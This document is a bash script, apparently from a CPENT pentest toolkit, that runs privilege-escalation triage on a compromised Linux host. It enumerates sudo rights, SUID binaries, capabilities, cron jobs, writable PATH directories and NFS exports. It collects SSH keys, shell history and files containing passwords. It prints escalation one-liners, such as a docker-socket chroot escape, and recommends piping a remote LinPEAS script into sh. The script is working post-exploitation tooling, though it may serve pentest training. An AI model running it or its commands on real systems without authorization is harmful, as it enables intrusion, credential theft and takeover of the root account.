#!/usr/bin/env bash

# ============================================================
# CPENT Toolkit - Linux Privilege Escalation Triage
#
# Usage (on a compromised Linux target):
#   ./linux_privesc.sh [output_dir]
#
# Checks: sudo, SUID/SGID, Capabilities, Cron, PATH hijack,
#         Writable files, NFS no_root_squash, kernel version,
#         Interesting files, env variables, Docker/LXC escapes
#
# Authorized penetration-testing / exam environments only.
# ============================================================

set -u

OUT="${1:-/tmp/.pe_$(date +%s)}"
mkdir -p "$OUT" 2>/dev/null

CYAN='\033[0;36m'; GREEN='\033[0;32m'; YELLOW='\033[1;33m'
RED='\033[0;31m'; BLUE='\033[0;34m'; NC='\033[0m'

ok()   { echo -e "${GREEN}[+]${NC} $1"; }
warn() { echo -e "${YELLOW}[!]${NC} $1"; }
info() { echo -e "${BLUE}[*]${NC} $1"; }
hit()  { echo -e "${RED}[!!!]${NC} $1"; }

echo -e "${CYAN}"
echo "============================================================"
echo "       LINUX PRIVILEGE ESCALATION TRIAGE"
echo "============================================================"
echo -e "${NC}"
echo "Running as: $(id)"
echo "Hostname  : $(hostname)"
echo "Output    : $OUT"
echo

# ─────────────────────────────────────────────
# 1. Kernel & OS Version
# ─────────────────────────────────────────────
info "=== 1. Kernel & OS Version ==="
{
    uname -a
    cat /etc/os-release 2>/dev/null || cat /etc/issue 2>/dev/null
} | tee "$OUT/01_kernel.txt"
echo

# ─────────────────────────────────────────────
# 2. Sudo Privileges
# ─────────────────────────────────────────────
info "=== 2. Sudo Privileges ==="
{
    sudo -l 2>/dev/null && echo "[SUDO OUTPUT ABOVE]" || echo "sudo -l returned error or requires password"
} | tee "$OUT/02_sudo.txt"

# Check for dangerous sudo entries
if sudo -l 2>/dev/null | grep -qiE 'NOPASSWD|ALL.*ALL|vi|vim|nano|less|python|perl|ruby|bash|sh|find|awk|nmap|env|cp|mv|tee'; then
    hit "Potentially exploitable sudo entry found! Check: $OUT/02_sudo.txt"
fi
echo

# ─────────────────────────────────────────────
# 3. SUID / SGID Binaries
# ─────────────────────────────────────────────
info "=== 3. SUID / SGID Binaries ==="
{
    find / -perm -4000 -type f 2>/dev/null
    echo "--- SGID ---"
    find / -perm -2000 -type f 2>/dev/null
} | tee "$OUT/03_suid_sgid.txt"

INTERESTING_SUIDS="python|perl|ruby|bash|sh|find|nmap|vim|vi|cp|mv|awk|tee|env|less|more|base64|wget|curl|socat|nc|netcat|openssl"
if grep -qE "$INTERESTING_SUIDS" "$OUT/03_suid_sgid.txt" 2>/dev/null; then
    hit "Interesting SUID binary found! Check GTFOBins: https://gtfobins.github.io"
    grep -E "$INTERESTING_SUIDS" "$OUT/03_suid_sgid.txt"
fi
echo

# ─────────────────────────────────────────────
# 4. Linux Capabilities
# ─────────────────────────────────────────────
info "=== 4. Linux Capabilities ==="
{
    getcap -r / 2>/dev/null
} | tee "$OUT/04_capabilities.txt"

if grep -qE 'cap_setuid|cap_net_raw|cap_dac_override|cap_fowner' "$OUT/04_capabilities.txt" 2>/dev/null; then
    hit "Dangerous capability found! Check: $OUT/04_capabilities.txt"
fi
echo

# ─────────────────────────────────────────────
# 5. Cron Jobs
# ─────────────────────────────────────────────
info "=== 5. Cron Jobs ==="
{
    crontab -l 2>/dev/null
    echo "--- System cron ---"
    cat /etc/crontab 2>/dev/null
    ls -la /etc/cron* 2>/dev/null
    cat /etc/cron.d/* 2>/dev/null
    echo "--- Cron.daily/hourly/weekly ---"
    ls -la /etc/cron.daily/ /etc/cron.hourly/ /etc/cron.weekly/ 2>/dev/null
} | tee "$OUT/05_cron.txt"
echo

# ─────────────────────────────────────────────
# 6. Writable Files & Directories
# ─────────────────────────────────────────────
info "=== 6. Writable Files & Directories ==="
{
    echo "--- World-writable directories ---"
    find / -writable -type d 2>/dev/null | grep -vE '^(/proc|/sys|/dev|/run|/tmp|/var/tmp)'
    echo
    echo "--- World-writable files (non-tmp) ---"
    find / -writable -type f 2>/dev/null | grep -vE '^(/proc|/sys|/dev|/run|/tmp|/var/tmp)' | head -n 30
} | tee "$OUT/06_writable.txt"

# Specifically flag passwd/shadow writable
if [ -w /etc/passwd ]; then hit "/etc/passwd IS WRITABLE - can add root user!"; fi
if [ -w /etc/shadow ]; then hit "/etc/shadow IS WRITABLE!"; fi
echo

# ─────────────────────────────────────────────
# 7. PATH Hijacking Check
# ─────────────────────────────────────────────
info "=== 7. PATH Hijacking ==="
{
    echo "Current PATH: $PATH"
    echo
    echo "Writable directories in PATH:"
    IFS=':' read -ra PDIRS <<< "${PATH:-/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin}"
    for dir in "${PDIRS[@]}"; do
        [ -w "$dir" ] && echo "  [WRITABLE] $dir" && hit "Writable PATH dir: $dir"
    done
} | tee "$OUT/07_path.txt"
echo

# ─────────────────────────────────────────────
# 8. Interesting Files (Passwords, Keys, Configs)
# ─────────────────────────────────────────────
info "=== 8. Interesting Files & Credentials ==="
{
    echo "--- /home directories ---"
    ls -la /home/ 2>/dev/null
    echo
    echo "--- SSH Keys ---"
    find /home /root /etc/ssh -name "*.pem" -o -name "id_rsa" -o -name "id_ecdsa" -o -name "authorized_keys" 2>/dev/null
    echo
    echo "--- History Files ---"
    cat /root/.bash_history 2>/dev/null | head -n 30
    cat ~/.bash_history 2>/dev/null | head -n 30
    cat ~/.zsh_history 2>/dev/null | head -n 30
    echo
    echo "--- Config files with passwords ---"
    grep -ril 'password\|passwd\|secret\|credential' /etc/ /var/www/ /opt/ 2>/dev/null | head -n 20
    echo
    echo "--- Database credentials ---"
    find / -name "wp-config.php" -o -name "config.php" -o -name ".env" -o -name "database.yml" 2>/dev/null | head -n 10
} | tee "$OUT/08_interesting_files.txt"
echo

# ─────────────────────────────────────────────
# 9. Running Processes & Services
# ─────────────────────────────────────────────
info "=== 9. Running Processes & Services ==="
{
    ps auxf 2>/dev/null || ps -ef 2>/dev/null
    echo
    echo "--- Listening ports (internal only) ---"
    ss -tlnp 2>/dev/null || netstat -tlnp 2>/dev/null
} | tee "$OUT/09_processes.txt"
echo

# ─────────────────────────────────────────────
# 10. NFS Exports (no_root_squash)
# ─────────────────────────────────────────────
info "=== 10. NFS Exports ==="
{
    cat /etc/exports 2>/dev/null
} | tee "$OUT/10_nfs.txt"

if grep -q 'no_root_squash' "$OUT/10_nfs.txt" 2>/dev/null; then
    hit "NFS export with no_root_squash found! Mount and create SUID binary for root!"
fi
echo

# ─────────────────────────────────────────────
# 11. Container Escape Checks (Docker/LXC)
# ─────────────────────────────────────────────
info "=== 11. Container Escape Checks ==="
{
    cat /proc/1/cgroup 2>/dev/null | head -5
    [ -f /.dockerenv ] && echo "[!] Inside Docker container!" || echo "Not in Docker"
    id | grep -q docker && echo "[!] User is in docker group!" || true
    ls -la /var/run/docker.sock 2>/dev/null && echo "[!] docker.sock accessible!" || true
} | tee "$OUT/11_containers.txt"

if [ -w /var/run/docker.sock ]; then
    hit "Docker socket is writable! Can escape to host root: docker run -v /:/mnt alpine chroot /mnt sh"
fi
echo

# ─────────────────────────────────────────────
# Summary
# ─────────────────────────────────────────────
{
    echo "============================================================"
    echo "         LINUX PRIVESC TRIAGE SUMMARY"
    echo "============================================================"
    echo "User   : $(id)"
    echo "Host   : $(hostname)"
    echo "Kernel : $(uname -r)"
    echo "Date   : $(date)"
    echo
    echo "Output files:"
    ls "$OUT/"
    echo
    echo "Manual next steps:"
    echo "  1. Run LinPEAS for comprehensive scan:"
    echo "     curl -sL https://linpeas.sh | sh"
    echo "  2. Run pspy to catch scheduled jobs:"
    echo "     ./pspy64 -pf -i 1000"
    echo "  3. Check GTFOBins for SUID/sudo entries:"
    echo "     https://gtfobins.github.io"
    echo "============================================================"
} | tee "$OUT/PRIVESC_SUMMARY.txt"

ok "Linux PrivEsc triage completed. Results in: $OUT"
